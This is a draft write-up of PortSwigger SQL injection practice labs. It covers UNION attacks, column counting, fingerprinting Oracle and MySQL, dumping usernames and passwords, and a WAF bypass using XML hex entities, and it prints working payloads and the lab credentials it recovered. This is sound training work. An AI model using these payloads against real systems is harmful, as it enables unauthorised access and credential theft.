---
aliases:
  - 
draft: true
tags:
  - portswigger_labs
  - writeups
  - SQL
  - SQLi
---
## SQLi Union Attack
### Determining the Number of Columns
>This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application's response, so you can use a UNION attack to retrieve data from other tables.
>
>The first step of such an attack is to determine the number of columns that are being returned by the query. You will then use this technique in subsequent labs to construct the full attack.
>
>To solve the lab, determine the number of columns returned by the query by performing a SQL injection UNION attack that returns an additional row containing null values.

![[SQLI Union Attack.png|500]]

Clicking on the Food & Drinks filter, I intercept the request:
![[SQLi Union Attack 1.png|500]]

Replacing it with a `'` returns an error, confirming SQLi vuln.

Since it's url encoded, I turn on the *URL encode as you type* setting. I send a set of `ORDER BY` payloads, incrementing the number until I get an error on 4, meaning there are **3 columns**.
``` 
Food+%26+Drink'+ORDER+BY+1--
Food+%26+Drink'+ORDER+BY+2--
Food+%26+Drink'+ORDER+BY+3--
Food+%26+Drink'+ORDER+BY+4--
```
I display the additional row containing null values using the following payload.
```
'UNION+SELECT+NULL,+NULL,+NULL--
```
Lab solved.
### Finding a Column Containing Text
>Similar to last lab, determine the columns then identify a column compatible with string data. The lab will provide a random value you need to make appear in the query results.
>
>Make the database retrieve the string: 'WNAqGJ'.

Repeat the `ORDER BY` payload from last lab, it's **3 columns**.

I send 3 payloads to test if the columns can display string data:
``` 
'UNION+SELECT+'A',+NULL,+NULL--
'UNION+SELECT+NULL,+'A',+NULL--
'UNION+SELECT+NULL,+NULL,+'A'--
```
Only the 2nd is successful, so only the 2nd column displays string. I modify the 2nd payload to display the string the lab wants.
``` 
'UNION+SELECT+NULL,+'WNAqGJ',+NULL--
```
Lab solved.
### Retrieving Data from Other Tables
>The database contains a different table called `users`, with columns called `username` and `password`.
>
>To solve the lab, perform a SQL injection UNION attack that retrieves all usernames and passwords, and use the information to log in as the `administrator` user.

Preliminary steps:
1. Confirm SQLi vuln with `'`.
2. Send `ORDER BY` payloads from [[#Determining the Number of Columns]], column number is **2**.
3. Send `UNION SELECT 'A'` payloads from [[#Finding a Column Containing Text]], **both** columns accept **string** data.

I send a Union attack targeting the `users` table, as per the lab description.
```
'+UNION+SELECT+username,+password+FROM+users--
```
I see the account `administrator` with password `ehvdeton6icj21rpf0p6`, use it to login.

Lab solved.
### Retrieving Multiple Values in a Single Column
>Same as last lab :p

Preliminary steps:
1. Confirm SQLi vuln with `'`.
2. Send `ORDER BY` payloads from [[#Determining the Number of Columns]], column number is **2**.
3. Send `UNION SELECT 'A'` payloads from [[#Finding a Column Containing Text]], only the **2nd** columns accept **string** data.

Unlike last lab, there's only one column that accepts string, so I concatenate `username` and `password` using the `||` operator.
```
'+UNION+SELECT+username+||+'~'+||+password+FROM+users--
```
This doesn't work, because my dumbass forgot to include the NULL first for the first column.
``` 
'+UNION+SELECT+NULL, username+||+'~'+||+password+FROM+users--
```
I see the credentials `administrator~7kw567tlv662yq9fq6pw`, use it to login.

Lab solved.
## SQLi Querying the Database Type and Version
### On Oracle
>This lab contains a SQL injection vulnerability in the product category filter. You can use a UNION attack to retrieve the results from an injected query.
>
>To solve the lab, display the database version string.

Preliminary Steps:
1. Confirm SQLi vuln with `'`.
2. Send `ORDER BY` payloads from [[#Determining the Number of Columns]], wait-

We encounter an error immediately on `' ORDER BY 1-- `. But it's not that the app has 0 columns, but that we're working with an *Oracle* database.

>[!Warning]+ Oracle must have FROM table in Query
>On Oracle databases, every `SELECT` statement must specify a valid table to select `FROM`, even if it doesn't query from a table.
>
>There is a built-in table on Oracle called `dual` which we can use for this purpose. For example: `UNION SELECT 'abc' FROM dual`.
>
>Inversely, if we get an error because we don't have the `FROM {table}`, then we know it's an Oracle database.

So we alter our `ORDER BY` payloads to fit Oracle syntax, and find out there are **2 columns**.
```
'+ORDER+BY+1+FROM+dual--
'+ORDER+BY+2+FROM+dual--
'+ORDER+BY+3+FROM+dual--
```
We do the same for our `UNION SELECT` payload:
``` 
'UNION+SELECT+'A',+NULL+FROM+dual--
```
This is a success, so the **first** column contains **string**.

We can use that column to retrieve `banner` from the built-in table `v$version` as per Oracle syntax, outputting a string of the database version.
``` 
'+UNION+SELECT+banner,+NULL+FROM+v$version--
```
Lab solved.
### on MySQL and Microsoft
Essentially the same as [[#On Oracle|last lab]] but with MySQL and Microsoft.

After confirming vuln with `'`, i try `ORDER BY` and get an error.
``` 
GET /filter?category='+ORDER+BY+1-- HTTP/2
```
Change it instead to:
``` 
GET /filter?category='+ORDER+BY+1--+ HTTP/2
```
This confirms that the database is *MySQL* since there must be a **space after --** for the comment to work.

After [[#Determining the Number of Columns|verifying column number]] (**2**) and [[#Finding a Column Containing Text|data type]] (**first contains string**), I craft the payload:
```
'+UNION+SELECT+%40%40version,+null--+ HTTP/2
```
Voila,it returns the database version `8.0.42-0ubuntu0.20.04.1`.

Lab solved.
## SQLi Listing the Database Contents
### On Non-Oracle Databases
### On Oracle
## Blind SQLi
### with Conditional Response
### with Conditional Errors
### Visible Error-based SQLi
### with Time Delays
### with Time Delays and Information Retrieval
### with Out-of-Band Interaction
### with Out-of-Band Data Exfiltration
## SQLi with Filter Bypass via XML encoding
> This lab contains a SQL injection vulnerability in its stock check feature. The results from the query are returned in the application's response, so you can use a UNION attack to retrieve data from other tables.
> 
> The database contains a `users` table, which contains the usernames and passwords of registered users. To solve the lab, perform a SQL injection attack to retrieve the admin user's credentials, then log in to their account.

Manipulate `storeid` value (like changing to 1+1) to see if there's a detectable response. There is, so SQLi is possible. Examining the request in burpsuite shows that it takes input in *XML* format.

Trying a normal union attack yields the response:
```
attack detected due to WAF defense
```

We bypass WAF filter by XML encoding the SQLi. Here we use the Hackvertor extension. We get `0 units`, something's still wrong.

Through trial and error, we deduce that `0 units` is returned when we try to get **more than one** column. 

To avoid this, we concatenate the columns we want, `username` and `password` from the `users` table, through the `||` operator, like below:
``` 
<storeId>
1 <@hex_entities>UNION SELECT username || ' - ' || password FROM users</@hex_entities>
</storeId>
```
This yields the username and password pairs for each user.

# References
https://portswigger.net/web-security/all-labs#sql-injection
   
